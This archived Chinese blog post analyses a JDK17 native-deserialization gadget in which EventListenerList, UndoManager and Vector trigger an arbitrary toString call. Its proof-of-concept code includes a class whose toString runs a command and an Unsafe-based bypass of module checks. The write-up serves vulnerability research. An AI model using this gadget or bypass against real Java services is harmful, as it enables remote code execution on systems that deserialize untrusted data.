---
title: EventListenerList触发任意toString
author: curlysean
blog_name: CurlySean's Blog
blog_url: https://curlysean.github.io/
source_url: https://curlysean.github.io/2025/08/27/EventListenerList%E8%A7%A6%E5%8F%91%E4%BB%BB%E6%84%8FtoString
published_at: '2025-08-27'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- JDK原生反序列化
summary: 这里是 CurlySean 的个人技术博客，记录漏洞研究、代码审计与攻防实践，整理可以复现、验证与继续推演的技术细节。
license: 版权归原作者所有
content_hash: sha256:247c00fd850eee04ec1604a37fc6aaa36eae2ea9995bd8c7f9b527f4a67d20d0
---

> **原文标题**：EventListenerList触发任意toString
> **作者 / 博客**：curlysean（[CurlySean's Blog](https://curlysean.github.io/)）
> **原文链接**：<https://curlysean.github.io/2025/08/27/EventListenerList%E8%A7%A6%E5%8F%91%E4%BB%BB%E6%84%8FtoString>
> **发布日期**：2025-08-27 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

FIELD NOTE / 2025

[Java ↗](/categories/Java/)

ON THIS PAGE

发布2025.08.27

更新2025.08.27

阅读**约 3 分钟**

标签**1**

## 前言

最近爆出来一个《高版本JDK下的Spring原生反序列化链》，本来想着学习一下最前沿的新东西，看了一下其它师傅的分析文章，好多没见过的知识点，慢慢补吧...

## 任意toString触发分析

这里我使用JDK17，因为最新的Spring原生反序列化链是基于JDK17的

### 攻击链分析

该链子的入口点为`EventListenerList#readObject`方法，首先调用`s.readObject`，将返回的对象强转为`EventListener`对象，因此我们需要找到一个可以强转为`EventListener`类的对象，且继承Serializable接口，可以进行序列化于反序列化

![EventListenerList触发任意toString](./images/01.webp)

最终找到的类是`UndoManager`类，它实现了`UndoableEditListener`接口，同时`UndoableEditListener`继承了`EventListener`类，因此这里我们可以将`UndoManager`强转为`EventListener`

![EventListenerList触发任意toString](./images/02.webp)

![EventListenerList触发任意toString](./images/03.webp)

同时`UndoManager`类继承了`compoundEdit`类，`compoundEdit`继承`AbstractUndoableEdit`类，`AbstractUndoableEdit`实现了`Serializable`接口

![EventListenerList触发任意toString](./images/04.webp)

![EventListenerList触发任意toString](./images/05.webp)

![EventListenerList触发任意toString](./images/06.webp)

回到`readObject`方法中，后面调用`add(tmp,l)`方法，这里的l就是我们的`UndoManager`

![EventListenerList触发任意toString](./images/07.webp)

进入`add`方法，这里会判断 l对象是否为t类型，如果不是，就会抛出一个异常，但是在异常对象中进行了字符串于对象的拼接，在这里就会调用到`UndoManager`对象的`toString`方法

![EventListenerList触发任意toString](./images/08.webp)

接下来我们就要跟到`UndoManager#toString`方法中，这里的limit和indexOfNextAdd都是INT类型，没有可以利用的地方，那么我们就跟`super.toString`

![EventListenerList触发任意toString](./images/09.webp)

会跟到`CompoundEdit#toString`方法中，可以看到`edits`为`Vector`类型，这里也会进行字符串与对象的拼接，这里就会调用`Vector#toString`方法

![EventListenerList触发任意toString](./images/10.webp)

![EventListenerList触发任意toString](./images/11.webp)

跟进`Vector#toString`，跟进`super.toString`方法，会走到`AbstractCollection#toString`方法中，在该方法中新建了一个迭代器，将对象传入`StringBuilder.append`方法中

![EventListenerList触发任意toString](./images/12.webp)

![EventListenerList触发任意toString](./images/13.webp)

`Vector`中的对象，我们可以通过`Vector.add`方法将恶意类传入

![EventListenerList触发任意toString](./images/14.webp)

跟进`StringBuilder.append`方法，然后跟进`String.valueOf`方法中，在这里就调用了`obj.toString`方法，这样我们就可以调用任意类的toString方法了

![EventListenerList触发任意toString](./images/15.webp)

![EventListenerList触发任意toString](./images/16.webp)

### 注意事项

需要注意在`EventListenerList#writeObject`序列化中，需要让`UndoManager`对象被这样写入`s.writeObject(l);`。

listenerList属性是一个Object列表，在该方法中写了一个for循环，可以看到`i+=2`，因此只有列表中的偶数位才会被`s.writeObject(l);`写入，因此在写入`UndoManager`对象前加一个Class即可

![EventListenerList触发任意toString](./images/17.webp)

## 攻击链POC

首先写一个恶意类

```java
public class User {
    public String name;

     public User(String name) {
         this.name = name;
     }

    @Override
    public String toString() {
        try{
            Runtime.getRuntime().exec("cacl");
        }
        catch(Exception e){}
        return name;
    }
}
```

然后写一个攻击链测试代码

需要注意的是，在JDK17中会进行模块检测，我们需要绕过。简单说Unsafe这里是用来修改我们调用类的模块，从而绕过模块检测。Unsafe是一个偏底层的函数，我们这里是通过找到Field的地址，然后修改其指向我们设置的值。

> 早在jdk9就开始了模块化，但是真正实施是在jdk17。模块化简单理解将就是 java为了安全有一些类不想让你直接调用，但是java模块里面的类又需要相互调用，所以反射和new一个对象的时候会对调用类和被调用类进行一个模块检测（这里不只是检测调用和被调用类的模块关系，还有其他判断）。好这里我们大概有个概念，jdk17 会进行模块检测

```java
public class Test {
    public static void main(String[] args) throws IOException, ClassNotFoundException, NoSuchFieldException, IllegalAccessException {
        //模块化绕过
        patchModule(Test.class, UndoManager.class);

        Vector vector = new Vector<>();
        vector.add(new User("user"));

        UndoManager undoManager = new UndoManager();
        Field edits = undoManager.getClass().getSuperclass().getDeclaredField("edits");
        edits.setAccessible(true);
        edits.set(undoManager, vector);

        EventListenerList eventListenerList = new EventListenerList();
        Field listenerList = eventListenerList.getClass().getDeclaredField("listenerList");
        listenerList.setAccessible(true);
        listenerList.set(eventListenerList, new Object[]{Class.class,undoManager});

        serialize(eventListenerList);
        unserialize("ser.bin");
    }

    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
    }
    public static Object unserialize(String Filename) throws IOException, ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(Filename));
        Object obj = ois.readObject();
        return obj;
    }

    private static void patchModule(Class clazz,Class goalclass){
        try {
            Class UnsafeClass = Class.forName("sun.misc.Unsafe");
            Field unsafeField = UnsafeClass.getDeclaredField("theUnsafe");
            unsafeField.setAccessible(true);
            Unsafe unsafe = (Unsafe)unsafeField.get(null);
            Object ObjectModule = Class.class.getMethod("getModule").invoke(goalclass);
            Class currentClass = clazz;
            long addr=unsafe.objectFieldOffset(Class.class.getDeclaredField("module"));
            unsafe.getAndSetObject(currentClass,addr,ObjectModule);
        } catch (Exception e) {
        }
    }
}
```

## 小结

虽然这并不是一个完整的攻击链，但是感觉它可以作为一个攻击面很大的入口点，在最新的《高版本JDK下的Spring原生反序列化链》就是这样的

[# JDK原生反序列化](/tags/JDK%E5%8E%9F%E7%94%9F%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)

[更新一篇
**Jackson中getter触发不稳定问题**](/2025/08/28/Jackson%E4%B8%ADgetter%E8%A7%A6%E5%8F%91%E4%B8%8D%E7%A8%B3%E5%AE%9A%E9%97%AE%E9%A2%98/)
[更早一篇
**Jackson反序列化**](/2025/08/26/Jackson%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)
